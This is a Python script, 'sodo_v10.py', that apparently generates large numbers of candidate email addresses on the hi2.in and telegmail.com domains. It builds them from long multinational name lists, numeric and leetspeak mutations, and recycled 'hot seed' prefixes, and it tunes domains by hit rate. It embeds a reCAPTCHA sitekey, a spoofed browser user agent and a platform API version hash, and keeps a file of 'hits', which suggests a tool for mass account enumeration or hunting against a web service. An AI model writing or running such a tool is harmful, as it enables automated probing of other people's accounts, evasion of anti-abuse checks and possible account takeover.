# language: Python 3, file: sodo_v10.py
# *v10 — MERGED: v99 + hi2_v1 domain-tune + hot_seeds + mutations + v93 MEGA_POOL + NICKNAMES*
# *dedup fix: seen_emails loaded from HITS_FILE on startup — zero hit repeats*
# *domain auto-tune: per-domain hit-rate → weighted domain pool rebuild*
# *hot_seeds: 55-slot ring of recent prefixes → generate_mutations expands each*
# *MEGA_POOL: 95k+ combinatorial + human-style names built once at startup*
# *pattern slots: max 25, rate*4500 (up from 20 / 3000)*

import requests
import time, os, random, secrets, uuid, json, base64, string
import urllib.parse
from collections import deque
from threading import Thread, Lock, local as _tlocal
from queue import Queue
import re as _re
from cfonts import render

clear = lambda: os.system('cls' if os.name == 'nt' else 'clear')

BLOKS_VERSION = "5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b"
DOMAINS = ['@hi2.in', '@telegmail.com']

# ─── HI2 CONSTANTS ────────────────────────────────────────────────────────────
_SITEKEY = "6LfEUPkgAAAAAKTgbMoewQkWBEQhO2VPL4QviKct"
_CO      = "aHR0cHM6Ly9oaTIuaW46NDQz"
_WEB_UA  = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"
)

def pick_domain():
    return '@hi2.in' if random.random() < 0.70 else '@telegmail.com'

# ─── DOMAIN AUTO-TUNE (state initialized in COUNTERS section below) ───────────
_domain_pool      = DOMAINS[:] * 5
_domain_pool_lock = Lock()

def rebuild_domain_pool():
    global _domain_pool
    new_pool = []
    for d in DOMAINS:
        checks = _domain_checks.get(d, 0)
        hits   = _domain_hits.get(d, 0)
        if checks < 40:
            slots = 5
        else:
            rate  = hits / max(1, checks)
            slots = max(2, min(18, int(rate * 3500) + 2))
        new_pool.extend([d] * slots)
    with _domain_pool_lock:
        _domain_pool = new_pool if new_pool else DOMAINS[:]

def pick_domain_tuned():
    with _domain_pool_lock:
        if not _domain_pool:
            return '@hi2.in' if random.random() < 0.70 else '@telegmail.com'
        return random.choice(_domain_pool)

# ─── HOT SEEDS ────────────────────────────────────────────────────────────────
hot_seeds = deque(maxlen=55)
hot_lock  = Lock()

EXPAND_SUFFIXES_MUT = ["","1","2","3","12","21","123","786","007","99","100","420","143","11","22","01","0","x","ig","pk","in"]

def generate_mutations(prefix_only):
    base = ''.join(c for c in prefix_only if c.isalnum())
    if len(base) < 3:
        return []
    muts = set()
    for es in EXPAND_SUFFIXES_MUT:
        muts.add(base + es)
    _lm = {'a':'4','e':'3','i':'1','o':'0','s':'5','t':'7'}
    lt = ''.join(_lm.get(c, c) for c in base.lower())
    muts.add(lt)
    for es in ["","1","12","786","007","x","ig"]:
        muts.add(lt + es)
    for y in ["24","25","26","2024","2025","2026","99","00","11"]:
        muts.add(base + y)
        if len(base) > 4:
            muts.add(base[:-1] + y)
    if len(base) >= 5:
        muts.add(base[:4] + random.choice(LAST_NAMES))
        muts.add(base[:5] + random.choice(["x","xx","ig","pro"]))
    if len(base) > 6:
        muts.add(base[:5])
        muts.add(base[:6] + random.choice("123456789"))
    alpha = ''.join(c for c in base if c.isalpha())
    if len(alpha) >= 4:
        muts.add(alpha)
        muts.add(alpha + random.choice(HOT_SUFFIXES[:80]))
    return list(muts)[:18]

def queue_mutations(prefix_only):
    muts = generate_mutations(prefix_only)
    with lock:
        for m in muts:
            for d in DOMAINS:
                full = m + d
                if full not in seen_emails:
                    seen_emails.add(full)
                    priority_queue.put((full, "hotseed"))

# ─── SOUTH ASIAN + ARAB NAMES (hi2.in heavy pool) ────────────────────────────
SA_NAMES = [
    # ── Hindi/North Indian male ───────────────────────────────────────────────
    "aryan","rahul","rohit","vikram","nikhil","ankit","deepak","sachin","suresh","rajesh",
    "amit","sumit","ravi","sanjay","vijay","manoj","arun","dinesh","ramesh","sunil",
    "aditya","ishaan","arjun","kabir","ayaan","aarav","vihaan","vishal","gaurav","pankaj",
    "naveen","ajay","akash","harsh","kunal","tarun","vivek","mohit","rohaan","shubham",
    "yash","kartik","rishabh","pranav","tejas","dhruv","naman","lakshya","aman","karan",
    "varun","tushar","sandeep","pradeep","rakesh","mukesh","yogesh","hitesh","ritesh","manish",
    "chirag","hardik","meet","parth","jay","raj","dev","om","ved","krish",
    "sunny","lucky","rinku","sonu","monu","bunty","pintu","pappu","raju","munna",
    "chotu","deepu","vicky","rocky","tony","ronny","danny","harry","prince",
    "mahesh","naresh","ganesh","akhilesh","amitabh","anirudh","ankush","anmol","anshul","anubhav",
    "apurv","arpit","ashish","ashok","ashutosh","atharva","aviral","ayush","bharat","bhaskar",
    "bhavesh","bhupendra","bipin","birendra","chandan","chetan","chirayu","darpan","darshan","dhairya",
    "dhananjay","dharmesh","dhrupad","digvijay","dilip","divyanshu","durgesh","gaurang","girish","govind",
    "gowtham","harish","harmeet","harshal","harshit","hemant","himanshu","ishan","jagdish","jaikumar",
    "jatin","jayant","jeet","jitendra","jitesh","kamlesh","kanhaiya","kapil","kartikeya","kaushal",
    "keshav","kishan","kishor","kuldeep","lalit","lokesh","mahendra","mayank","milind","mithun",
    "mukul","nagesh","narayan","narendra","neeraj","nilesh","niranjan","nirav","nirmal","nishant",
    "nitesh","nitin","omkar","pawan","piyush","prabhakar","pradip","pramod","prashant","pratap",
    "praveen","pravesh","punit","purushottam","raghu","rajeev","rajiv","ramakant","ranjit","ravindra",
    "ravish","reyansh","sachet","sagar","saket","samarth","sameer","sandip","sanjiv","santosh",
    "sarvesh","satish","satya","saurabh","shailendra","shailesh","shashank","shekhar","shiven","shrikant",
    "shubh","shyam","siddharth","siddhesh","soham","sourabh","subhash","sudhakar","suhas","sujit",
    "sumanth","suraj","surendra","swapnil","tirth","uday","umesh","utkarsh","vaibhav","vardhan",
    "vedant","vibhav","vidyut","vikrant","vilas","vinay","vineet","vipul","viraj","vishwas",
    "yashraj","yogendra","yuvraj","rudraksh","mithilesh","sahil","saif","saheb","tanuj",
    "neerav","darsh","vivaan","shivansh","divyansh","agastya","daksh","shreyansh","shlok","arush",
    # ── South Indian male ─────────────────────────────────────────────────────
    "murugan","selvam","karthi","subramaniam","rajasekaran","shanmugam","venkatesan","natarajan","annamalai","duraisamy",
    "kumarasamy","marimuthu","muthuswamy","palanisamy","saravanan","senthil","sivakumar","sundaram","thangavel","velmurugan",
    "venkatesh","srinivas","ramakrishna","nagarjuna","manjunath","basavanna","veeranna","somashekhar","chandrashekhar","prabhakar",
    "vijayakumar","sureshkumar","jayakumar","rajkumar","ajithkumar","prashanth","sathish","selvakumar","dineshkumar",
    "balasubramanian","subrahmanyam","krishnamurthy","lakshmanan","arumugam","deivasigamani","ganesan","ilayaraja","muthukumar","rajendran",
    # ── Punjabi male ─────────────────────────────────────────────────────────
    "gurpreet","harpreet","jaspreet","manpreet","navdeep","sukhdeep","amritpal","balwinder","daljit","dilpreet",
    "gurbakhsh","gurmeet","gurvinder","harjinder","harjit","harminder","inderjit","jagjit","karanjit","kuldip",
    "kulwant","lakhbir","lakhwinder","lovpreet","navneet","parminder","ravinder","sarabjit","satinder","satnam",
    "sukhwinder","surinder","tejinder","varinder","gurdeep","pardeep","sandeep","preetinder","rupinder","davinder",
    # ── Bengali male ─────────────────────────────────────────────────────────
    "souvik","abhijit","subhojit","saptarshi","rajib","ranajit","sandipan","santanu","soumitra",
    "srikanto","subroto","anirban","arnab","debashis","debraj","rishav","saikat","sayak","somnath",
    "subhankar","subrata","supriyo","suvadeep","suvojit","tanmoy","tuhin","ujjal","barun",
    # ── Gujarati male ────────────────────────────────────────────────────────
    "jignesh","bhavesh","jigar","chintan","dhaval","jayesh","kirit","mehul","milan","mitesh",
    "navin","paresh","rushabh","chirag","dhruv","fenil","hardik","hemang","ketan",
    "lalit","mahesh","manish","mayur","mihir","naresh","niraj","nitesh","paras","parth",
    # ── Marathi male ─────────────────────────────────────────────────────────
    "amol","omkar","nilesh","swapnil","abhijit","milind","mohan","mangesh",
    "prasad","prashant","rajendra","sanket","vidyadhar","vinayak","satish","shreyas","suyash","tejas",
    # ── Hindi/North Indian female ─────────────────────────────────────────────
    "priya","pooja","neha","aarti","divya","sneha","riya","simran","kajal","anjali",
    "kavya","shreya","kiran","meena","laxmi","sunita","geeta","rekha","usha","shilpa",
    "swati","pallavi","deepika","isha","nisha","ritu","komal","seema","reema","trisha",
    "disha","aisha","naina","payal","sonal","ruhi","tanvi","avni","vidhi","khushi",
    "muskan","mehak","nidhi","riddhi","siya","pinki","rinki","mitu","baby","sweety",
    "gudiya","munni","rani","radha","sita","gita","lata","anita","mamta","sapna",
    "pushpa","kamla","sarla","bimla","vimla","aakanksha","aaradhya","aditi","aishwarya","akshara",
    "amrita","ananya","anupriya","anushka","aparna","archana","arushi","ashwini","avantika","bhavana",
    "chandni","chhavi","deepa","deepali","deeksha","devika","durga","esha","farida",
    "gauri","hansika","harsha","heena","hema","himani","indira","ishita","janki","jaya",
    "jyoti","kalpana","kalyani","kamini","kanchan","kavita","kirti","kratika","kusum",
    "madhuri","mahima","mamata","manasi","manisha","manjula","mansi","megha","meghna","menaka",
    "mitali","monisha","mugdha","namrata","nayana","neelam","neeta","parvati","poonam","prachi",
    "pragya","pranjali","prarthana","pratibha","pratima","preeti","preethi","prerna","prisha","priyanka",
    "punam","rajani","rakhi","rashmi","ratna","renu","renuka","rima","ritika","rupal",
    "rupali","sandhya","sangita","shailaja","shakuntala","shanti","shikha","shraddha","shruti",
    "shubhangi","shweta","simi","smita","sowmya","subhadra","sudha","sugandha","sujatha","sunaina",
    "sunanda","sundari","sunetra","sushma","tanisha","tanya","taruna","tripti","tulsi","urvashi",
    "varsha","vasudha","vaishali","veena","vibha","vidya","vijaya","vimala","vineeta","yamini",
    "yogita","zara","noor","mehak","saba","tara","sana","palak","twinkle","monika",
    # ── South Indian female ───────────────────────────────────────────────────
    "meenakshi","bharathi","kousalya","revathi","kamakshi","sumathi","vani","kaveri","amudha","chitra",
    "dhanalakshmi","geetha","gomathi","indumathi","kalaivani","kamatchi","kanimozhi","kavitha","keerthana","lakshmipriya",
    "lalitha","madhavi","malathi","manimegalai","muthammal","nirmala","padmavathi","prabhavathi","pushpam","rajeswari",
    "rathna","rukmini","saraswathi","savithri","selvi","shanthini","shobana","sivakami","sridevi","subashini",
    "suganthi","suganya","tamilarasi","thendral","umamaheswari","valli","vasantha","vijayalakshmi","sowmya","saranya",
    "divyabharathi","jayalakshmi","mahalakshmi","ponmalar","rajalakshmi","ramya","sangeetha","santhiya","saroja",
    # ── Bengali female ────────────────────────────────────────────────────────
    "suchitra","sutapa","rituparna","arpita","payel","sampurna","sharmistha","somrita","sukanya","tapasi",
    "indrani","kasturi","moumita","nandita","rupali","sanghamitra","sanjukta","saswati","shubha",
    "sima","sohini","sumita","susmita","swarna","tanushri","tiyasa","barnali","bipasha","chumki",
    "debolina","gargi","jayita","jhuma","kaberi","kalyani","keya","mandira","mimi","namita",
    "purnima","ratnabali","ritika","shatabdi","srijita","sripa","sudipta","sunetra","sutirtha",
    # ── Punjabi female ────────────────────────────────────────────────────────
    "harsimran","ramandeep","jasleen","manleen","navleen","prabhjot","simranjit","sukhjit","tejpal",
    # ── Gujarati female ──────────────────────────────────────────────────────
    "hetal","mital","kinjal","dhruvi","foram","jalpa","bhavna","bhumika","drashti","hansika",
    "hiral","jigna","komal","kruti","madhuri","megha","mona","nita","poonam",
    "purvi","sejal","shilpa","shital","smita","sonal","trisha","vibha",
    # ── Pakistani/Bangladeshi ────────────────────────────────────────────────
    "imran","bilal","hamza","usman","ahsan","faisal","tariq","nadeem","asad","kamran",
    "rahim","karim","shakil","tanveer","rizwan","shahid","waseem","naveed","farhan","junaid",
    "zubair","waqar","babar","danish","salman","zain","syed","muhamad","osama","adnan",
    "hassan","ali","umar","umer","talha","saad","waleed","owais","ahmed","raza",
    "zohaib","numan","taimur","hashim","muzammil","dawood","suleman","noman","saleem","zahid",
    "pervez","aslam","ghulam","zafar","mumtaz","nazim","javed","shoaib","shahzaib","shahzad",
    "zeeshan","nasir","naeem","naseer","saqlain","aaqib","inzamam","arbaz","asim","atif",
    "ayesha","fatima","nadia","hina","rabia","amna","zainab","bushra","sobia",
    "maham","nimra","iqra","mehwish","anum","rida","maryam","alina","sumera","huma",
    "areeba","rimsha","kinza","laiba","hoorain","tooba","minahil","faiza","zoha",
    "hira","nawal","maira","areesha","mahira","sidra","eman","tahira","shabnam",
    "nasreen","rukhsana","saima","shabana","samia","nargis","sumbal","lubna","raheela","sitara",
    "nida","parveen","tahmina","tashfia","shirin","maheen","saniya","ramsha","momina","abida",
    # ── Afghan/Pashto ────────────────────────────────────────────────────────
    "ahmadullah","rahimullah","nasrullah","bismillah","habibullah","noorullah","faridullah","ghulam","sardar","sher",
    "yousaf","obaid","obaidullah","zabihullah","shafiullah","ziaulhaq","hizbullah","nazir","hafiz","basir",
    "bashir","amanullah","aminullah","khairullah","zarif","zulmai","zalmai","zia","mirwais","faizullah",
    "ajmal","atiqullah","jawad","ihsanullah","ezatullah","tamim","samiullah","sarfaraz","nawab","ghani",
    "akhtar","javid","zarghuna","spozmai","latifa","mahgul","gulnaz","shakila","malalai","soraya",
    "zuhra","marwa","mursal","sediqa","freshta","hawa","shafiqa","razia","nazifa","shaima",
    "tamana","zarmeena","halima","ruqia",
    # ── Nepali ───────────────────────────────────────────────────────────────
    "bikash","saroj","pradip","nabin","nabeen","binod","binay","bijay","govinda","hari",
    "prem","roshan","sudeep","sujan","bibek","bishnu","kishor","lokendra","nirajan","paras",
    "rajan","saurav","shekhar","shiva","tilak","upendra","yam","yubraj","anita","binita",
    "dipa","kabita","kanchan","mala","maya","nirmala","parbati","renu","resham","rita",
    "rupa","sabitri","sanju","sapana","sarswoti","sarita","savitri","srijana","sweta","uma",
    # ── Sri Lankan (Sinhalese) ────────────────────────────────────────────────
    "nuwan","chaminda","sanath","ajith","mahela","lasith","thilan","tharanga","suranga","upul",
    "chatura","dimuth","lahiru","niroshan","dasun","pathum","wanindu","dilrukshi","chamari","hasini",
    "nilmini","sachini","sandamali","sewwandi","thilini","uthpala","nadeesha","hiruni","kaushalya",
    "madushika","piyumi","rashmi","ridma","thilanka","uresha",
    # ── Arab male ────────────────────────────────────────────────────────────
    "amir","omar","hassan","yusuf","farouk","sami","kareem","zaid","tarek","khalid",
    "majid","walid","samir","adel","bassam","nasser","fawaz","saleh","anas","faris",
    "abdulla","mohamad","mohammad","mahmoud","mustafa","ibrahim","ismail","yousef","salem",
    "nabil","wael","mazen","rami","hani","marwan","yasir","amr","tamer","khaled",
    "mansur","hatim","rashid","rasheed","turki","sultan","fahad","nawaf","talal",
    "bader","bandar","saud","naif","hamdan","saeed","humaid","obaid","zayed","hamad",
    "tamim","jasim","raed","mishal","bassel","maher","moaz","layth","qais","ziad",
    "sharif","taher","waheed","wissam","abdulaziz","abdulrahman","abdulkarim","abdulhamid","abdulmalik","abdullatif",
    # ── Arab female ──────────────────────────────────────────────────────────
    "layla","mariam","yasmin","rania","dina","hana","lina","rana","reem",
    "mona","dalia","nada","ghada","heba","ola","mai","amal","abeer","dana",
    "lujain","reema","hessa","shaikha","maitha","hend","amira","haneen","inas","jumana",
    "kholoud","mawaddah","maysoon","nahed","nawal","nihad","noha","raghda","rahaf","rand",
    "raneem","rawan","reham","rima","ruba","rula","saba","sahar","samar","samira",
    "suha","suhaila","tahani","thurayya","wafa","wedad","yusra","bushra","fadwa","ghufran",
    # ── North African (Moroccan/Algerian/Tunisian/Egyptian) ───────────────────
    "yassine","amine","hamza","hicham","reda","younes","ayoub","zakaria","soufiane","ilyas",
    "badr","othmane","marouane","oussama","imad","rachid","hossam","mostafa","khaled","sherif",
    "yehia","amro","tamer","hatem","ayman","osama","hazem","tarek","wael","eslam",
    "fatima","khadija","zineb","sara","leila","meryem","amina","hafsa","rim","kawtar",
    "rania","hind","siham","ikram","ghizlan","loubna","manal","noura","salma","wafa",
    "yasmine","karima","aicha","houda","lina","nadia","samira","sabrina","asma","hanane",
    # ── Central Asian (Uzbek/Kazakh/Kyrgyz/Tajik) ─────────────────────────────
    "bobur","jasur","sardor","ulugbek","eldor","javlon","sarvarbek","doniyor","nodir","muzaffar",
    "alisher","oybek","sherzod","behruz","farhodjon","laziz","mirzo","obid","otabek","shohruh",
    "tohir","umid","zafar","zohid","dilnoza","gulnora","hulkar","mahliyo","maftuna","mohira",
    "nargiza","nilufar","ozoda","sarvinoz","shahlo","yulduz","zulfiya","feruza","iroda","kamola",
    "lola","madina","malika","nozima","oydin","sevinch","sitora","umida","ziyoda",
    "aibek","akhmet","alibek","arman","askar","baurzhan","bekzat","dauren","dias","erlan",
    "galymzhan","kairat","marat","nurbek","nurlan","ruslan","sultan","yerlan","yerbol","zhandos",
    "aigerim","ainur","aliya","dinara","farida","gulnara","marzhan","nurgul","saule","symbat",
    "ulzhan","zarina",
    # ── Iranian/Persian ───────────────────────────────────────────────────────
    "arash","sina","reza","mehdi","hossein","shervin","armin","pouya","kian","babak",
    "kaveh","farhad","nima","kamyar","shahram","shayan","payam","parsa","pejman","peyman",
    "farbod","ashkan","bardia","borna","danial","ehsan","erfan","farshad","farzad","farzin",
    "hamed","javad","majid","matin","mojtaba","morteza","mostafa","nader","omid","parviz",
    "pedram","pouyan","ramin","rasool","saeid","sajjad","shahab","shahin","vahid","yashar",
    "leila","zahra","fatemeh","shirin","parisa","niloofar","fereshteh","golnaz","nazanin","shadi",
    "baran","bahar","neda","mahsa","mina","mitra","mojgan","nasim","nasrin","naz",
    "parastoo","pegah","roya","reyhaneh","sanaz","sarina","setareh","shahrzad","soheila","solmaz",
    "tahmineh","taraneh","vida","yasaman","yekta","elnaz","elaheh","masoumeh","saeedeh","soghra",
]

# ─── GLOBAL NAMES (telegmail pool + SA_NAMES base) ───────────────────────────
GLOBAL_NAMES = SA_NAMES + [
    # ── Indonesian ───────────────────────────────────────────────────────────
    "budi","andi","rizki","fajar","dian","sari","dewi","maya","rina","nina",
    "agus","wahyu","eko","hendra","ferry","rudi","dedi","iwan","sinta","wulan",
    "fitri","indah","ratna","sri","yanti","ani","ahmad","nurul","siti","mohd",
    "bagus","bayu","cahyo","dimas","edo","felix","gilang","hafidz","irfan","joko",
    "kevin","lukman","mario","naufal","okta","putra","rendi","satria","tegar",
    "ujang","vino","wahid","yudi","zaki","ayu","bunga","citra","dita",
    "eka","farida","habibah","ida","julia","kartika","lestari","mira","nita",
    "ocha","putri","qonita","siska","tina","ulfa","vivi","winda","yuni",
    # ── Malaysian ────────────────────────────────────────────────────────────
    "aziz","hafiz","syafiq","haziq","amirah","faizal","hanis","afiq","asyraf","hidayah",
    "izzat","jannah","khairul","luqman","maisarah","nadhira","syahmi",
    "taufiq","umairah","zulaikha","aishah","balqis","darwisyah","erma","farhana","ghazali","izzati",
    "ikhwan","jasmin","liyana","muzzammil","nabila","othman","qistina","rafidah",
    # ── Filipino ─────────────────────────────────────────────────────────────
    "mark","jerome","vincent","christian","grace","joy","angel","joseph","juan","maria",
    "jose","carlo","princess","angelica","rhea","christy","divine","lovely","myra","gina",
    "nelly","mylene","raquel","teresita","lourdes","corazon","ligaya","maribel","rosario","luz",
    "mercedes","remedios","esperanza","cecilia","carmela","zenaida","leticia","luisa","milagros","paz",
    "purificacion","socorro","soledad","rosalinda","rolando","romeo","rodrigo","rafael","reynaldo","renato",
    "rodolfo","rogelio","ronaldo","rudy","crisanto","bernardo","ernesto","virgilio","danilo",
    "clarita","erlinda","felicitas","hermilyn","imelda","josefa","lolita","marcelina","norma",
    "ofelia","perla","rosita","salvacion","teofila","victorina","wilhelmina","yolanda",
    # ── Vietnamese ───────────────────────────────────────────────────────────
    "nguyen","tran","le","pham","hoang","vo","minh","duc","hung","tuan",
    "anh","binh","chinh","dung","giang","hai","huong","khanh","lan","long",
    "mai","nam","nga","nhung","phong","quynh","son","thanh","thao","thu",
    "trang","trinh","van","xuan","yen","hieu","khoa","lam","linh","luan",
    "ngan","nhon","phuong","quang","sang","tien","tin","toan","trong","truong",
    # ── Thai ─────────────────────────────────────────────────────────────────
    "somchai","somsak","narong","wanchai","surachai","surin","kamon","teerayuth","prayut","artit",
    "sombat","nattapong","nuttapong","kritsana","krit","pichit","prapat","thanat","thana","apirak",
    "nida","natchaya","pim","warisa","fah","bow","wan","mod","nueng","sai",
    "suda","sumalee","supranee","suwanna","thida","wipada","wassana","parichat","natthida","siriporn",
    # ── Myanmar ──────────────────────────────────────────────────────────────
    "aung","kyaw","myint","thant","zaw","lwin","myo","naing","nyi","saw",
    "soe","tun","win","htet","phyo","sithu","thiha","aye","khin","kyi",
    "moe","mya","nge","nyo","su","thida","yee","yi","cho","ei",
    "hnin","hsu","honey","khine","nway","sandar","shwe","thet","wai","yamin",
    # ── Chinese ──────────────────────────────────────────────────────────────
    "wei","lei","fang","min","jing","ling","hong","ping","yang","xiao",
    "jun","ming","bin","tao","hao","xu","zhen","li","wang","zhang",
    "chen","liu","zhao","wu","sun","zhou","cheng","luo","guo","he",
    "xin","qian","yan","yun","zhu","feng","xue","xiang","kun","rui",
    "ting","shuang","yong","jian","qiang","liang","shan","hai","dong","gang",
    "mei","hua","lan","jin","yin","yue","xia","qing","sha","na",
    # ── Japanese ─────────────────────────────────────────────────────────────
    "kenji","yuki","haruto","sota","yui","mio","rin","aoi","hana","sakura",
    "riku","kaito","ryota","yuto","hinata","nana","kana","sora","ren","nao",
    "takeshi","hiroshi","kazuki","makoto","noboru","osamu","saburo","taro","yasuo","zentaro",
    "akemi","chie","fumiko","hikaru","izumi","junko","kazuko","machiko","naoko","noriko",
    "reiko","sachiko","tamako","umeko","yasuko","yoshiko","yoko","akiko","emiko","fumie",
    # ── Korean ───────────────────────────────────────────────────────────────
    "jisoo","minho","taehyung","jimin","soyeon","minji","yeji","ryujin","hyunjin","seungmin",
    "jihoon","junhoe","jinhwan","yunhyeong","chanwoo","donghyuk","hanbin","bobby","yunho",
    "sehun","chanyeol","baekhyun","suho","kyungsoo","jongin","jongdae","minseok",
    "jiyeon","hyuna","sunmi","hyorin","eunji","hyeri","yooa","yubin","hyoyeon","taeyeon",
    "seolhyun","tzuyu","nayeon","jihyo","momo","sana","mina","dahyun","chaeyoung","jeongyeon",
    "sejeong","chaeyeon","chungha","minyoung","jooyeon","hyejin","eunseo","luda","dawon","yeoreum",
    # ── Nigerian / West African ───────────────────────────────────────────────
    "kwame","kofi","ama","abena","kojo","yaw","emeka","chidi","ngozi","amaka",
    "tunde","seun","tobi","dayo","femi","ade","sola","lola","kemi","yemi",
    "amara","fatou","mariama","ibrahima","moussa","amadou","samuel","daniel","grace","faith",
    "chukwuemeka","chinedu","obinna","chisom","amarachi","chinaza","oluwaseun","oluwafemi","oluwadamilola","oluwakemi",
    "oluwabunmi","oluwaseyi","oluwatoyin","oluwatobiloba","opeyemi","olamide","olawale","olabisi","olayinka","taiwo",
    "kehinde","adewale","adebayo","adewumi","adeyemi","adeola","adekunle","adebimpe","ademola","abiodun",
    "abiola","abisola","abimbola","akinwale","akinola","akintunde","akinwunmi","afolabi","agboola","akanni",
    "babatunde","biodun","bolanle","chiamaka","chidinma","chinyere","chizaram","damilola","ebunoluwa","ekundayo",
    "funmilayo","gbolahan","ifeanyi","ifunanya","ijeoma","ikenna","ikem","iyanuoluwa","jemima",
    "kelechi","kenechukwu","kosi","kunle","lateef","leke","morenike","mudiaga","ndidi","nneka",
    "nwachukwu","obiageli","ogechi","oghenekaro","okechukwu","okeke","okolie","okonkwo",
    "oluwafunmilayo","oluwatobi","omotayo","omotola","omowunmi","onome","ore","osita","ositadimma","ovie",
    "oyinkan","peace","precious","rejoice","ronke","sunday","temitope","testimony","tokunbo","victory",
    # ── East African ─────────────────────────────────────────────────────────
    "njoroge","wanjiru","kamau","mwangi","kariuki","ouma","otieno","odhiambo","achieng","awuor",
    "makena","wambui","wanjiku","nyambura","githii","githinji","maina","mugo","muthoni","waweru",
    "abdi","amina","ifrah","mohamud","sahra","shukri","ubah","xalimo",
    # ── Ethiopian/Eritrean ────────────────────────────────────────────────────
    "abebe","girma","tesfaye","kebede","yohannes","haile","dawit","solomon","biruk","ermias",
    "tewodros","yonas","amanuel","biniyam","eyob","fiker","getahun","hailemariam","israel","kaleb",
    "lealem","mebratu","michael","netsanet","tekeste","tsegay","wondwossen","zerihun",
    "mekdes","hiwot","tigist","selamawit","bethlehem","hirut","almaz","aynalem","birhan","birke",
    "eden","fikrte","genet","hana","kidist","liya","mahlet","nardos","rahel","rediet",
    "selam","senayt","sofiya","tsehay","woinishet","yeshi","zeritu","luwam","meron","ribka",
    # ── South African (Zulu/Xhosa/Sotho) ─────────────────────────────────────
    "thabo","sipho","nkosi","siyanda","sithembile","lungelo","mthokozisi","sandile","siyabonga",
    "nomcebo","nokukhanya","nonhlanhla","nompumelelo","nontobeko","nothando","lungile","mthunzi","muzi","sifiso",
    "thulisile","lerato","tshepo","mpho","kgomotso","boitumelo","tebogo","palesa","puleng","nompumelelo",
    "ntombi","nomsa","zanele","nokwanda","ayanda","sibusiso","sibongile","bongani","simphiwe","themba",
    # ── Turkish ──────────────────────────────────────────────────────────────
    "mehmet","ahmet","huseyin","osman","fatma","ayse","zeynep","elif","merve","esra",
    "burak","serkan","emre","murat","onur","busra","pinar","irem","bahar","semra",
    "mustafa","hasan","ibrahim","yusuf","furkan","emir","baran","deniz",
    "arda","berk","can","dogu","ege","enes","eren","ethan","fatih","gokhan",
    "ayla","berrak","cagla","dilara","gizem","hazal","ilayda","ipek","isin","kubra",
    "naz","neslihan","nilay","oya","ozge","petek","rukiye","selma","sultan","tugba",
    # ── Latin American ───────────────────────────────────────────────────────
    "luis","carlos","jorge","alejandro","david","carmen","ana","laura","paula","elena",
    "diego","andres","sebastian","nicolas","valentina","lucia","mariana","catalina","andrea","diana",
    "jose","juan","miguel","antonio","manuel","francisco","fernando","roberto","gabriel","rafael",
    "javier","sergio","oscar","victor","pedro","pablo","mario","daniel","alberto","alejandra",
    "sofia","isabela","fernanda","camila","isabella","natalia","daniela","paola","monica","veronica",
    "adriana","jessica","karla","brenda","claudia","patricia","rosa","nora","silvia","teresa",
    "mauricio","esteban","ivan","rodrigo","ernesto","hernan","santiago","ignacio","matias","facundo",
    "agustin","gonzalo","leandro","franco","axel","valentino","thiago","lautaro","joaquin","bruno",
    # ── Brazilian ────────────────────────────────────────────────────────────
    "joao","pedro","matheus","thiago","rafael","bruno","gustavo","isabela","fernanda","camila",
    "lucas","gabriel","leonardo","guilherme","henrique","felipe","leandro","rodrigo","anderson","marcelo",
    "bianca","leticia","julia","larissa","sabrina","priscilla","renata","aline","jessica","paula",
    "mariana","natalia","tatiana","simone","viviane","valeria","vanessa","rosana","roberta","regiane",
    "caio","vitor","igor","murilo","renato","fabio","alex","edson","wellington","gleison",
    "thamires","dayane","bruna","nathalia","rayane","suellen","geovana","yasmin","kauane","talita",
    # ── European (German) ────────────────────────────────────────────────────
    "max","felix","leon","paul","jan","lena","anna","julia","lisa","sophie",
    "hans","klausx","werner","wolfgang","heinz","thomas","michael","stefan","markus","andreas",
    "tobias","florian","jonas","lukas","moritz","philipp","fabian","tim","nico","jan",
    "ursula","ingrid","hildegard","helga","ruth","renate","brigitte","sabine","monika","karin",
    "petra","nicole","katharina","christina","stefanie","sandra","melanie","claudia","andrea","ulrike",
    "hannah","lara","leonie","mia","emilia","charlotte","amelie","johanna","maria","franziska",
    # ── European (French) ────────────────────────────────────────────────────
    "lucas","hugo","gabriel","arthur","thomas","lea","emma","chloe","manon","camille",
    "baptiste","axel","etienne","mathieu","quentin","jerome","nicolas","romain","vincent","stephane",
    "inès","elise","margot","alice","juliette","oceane","pauline","mathilde","lucie","amelie",
    # ── European (Polish/Czech/Hungarian/Romanian/Greek/Dutch/Scandinavian) ───
    "piotr","pawel","tomasz","krzysztof","marek","andrzej","lukasz","michal","jakub","bartosz",
    "rafal","mateusz","kamil","grzegorz","wojciech","szymon","dariusz","mariusz","robert","marcin",
    "katarzyna","malgorzata","agnieszka","krystyna","elzbieta","zofia","aleksandra","natalia","paulina","marta",
    "ewa","joanna","karolina","magdalena","weronika","klaudia","monika","justyna","izabela","sylwia",
    "ion","gheorghe","mihai","vasile","constantin","florin","adrian","marius","bogdan","ciprian",
    "cristian","razvan","sorin","viorel","alexandru","andrei","catalin","daniel","gabriel","ionut",
    "elena","ana","ioana","adriana","alina","andreea","carmen","cristina","diana","gabriela",
    "luminita","madalina","mihaela","raluca","roxana","simona","teodora","larisa","ramona","oana",
    "nikos","giorgos","kostas","dimitris","yiannis","vasilis","panagiotis","christos","spiros","lefteris",
    "stavros","thanasis","antonis","petros","manolis","stelios","thanos","takis","aggelos","michalis",
    "eleni","katerina","dimitra","vasiliki","sofia","despina","georgia","konstantina","panagiota","anastasia",
    "fotini","kalliopi","kyriaki","lambrini","marina","nikoleta","chrysa","evgenia","irini","zoe",
    "jan","piet","maarten","joost","bas","thijs","sander","ruud","henk","wim",
    "daan","levi","lars","tom","jesse","niels","bram","ruben","joep","mathijs",
    "lotte","floor","noor","roos","saar","eline","lisanne","marije","iris","tessa",
    "bo","ilse","lies","inge","hanneke","joke","corina","eveline","roos","anouk",
    "lars","erik","johan","anders","mikael","carl","per","jonas","henrik","mattias",
    "emil","oskar","gustav","alfred","axel","viktor","linus","simon","filip","arvid",
    "maria","linnea","sara","maja","klara","hanna","elin","amanda","ida","ebba",
    "alva","agnes","alice","elsa","frida","lina","isabelle","lovisa","sofia","matilda",
    # ── European (British/American/Australian) ────────────────────────────────
    "james","jack","george","harry","charlie","oliver","emily","lily","jessica","ella",
    "noah","liam","ethan","mason","logan","aiden","jackson","sebastian","jayden","mateo",
    "emma","olivia","ava","sophia","isabella","mia","abigail","harper","evelyn","elizabeth",
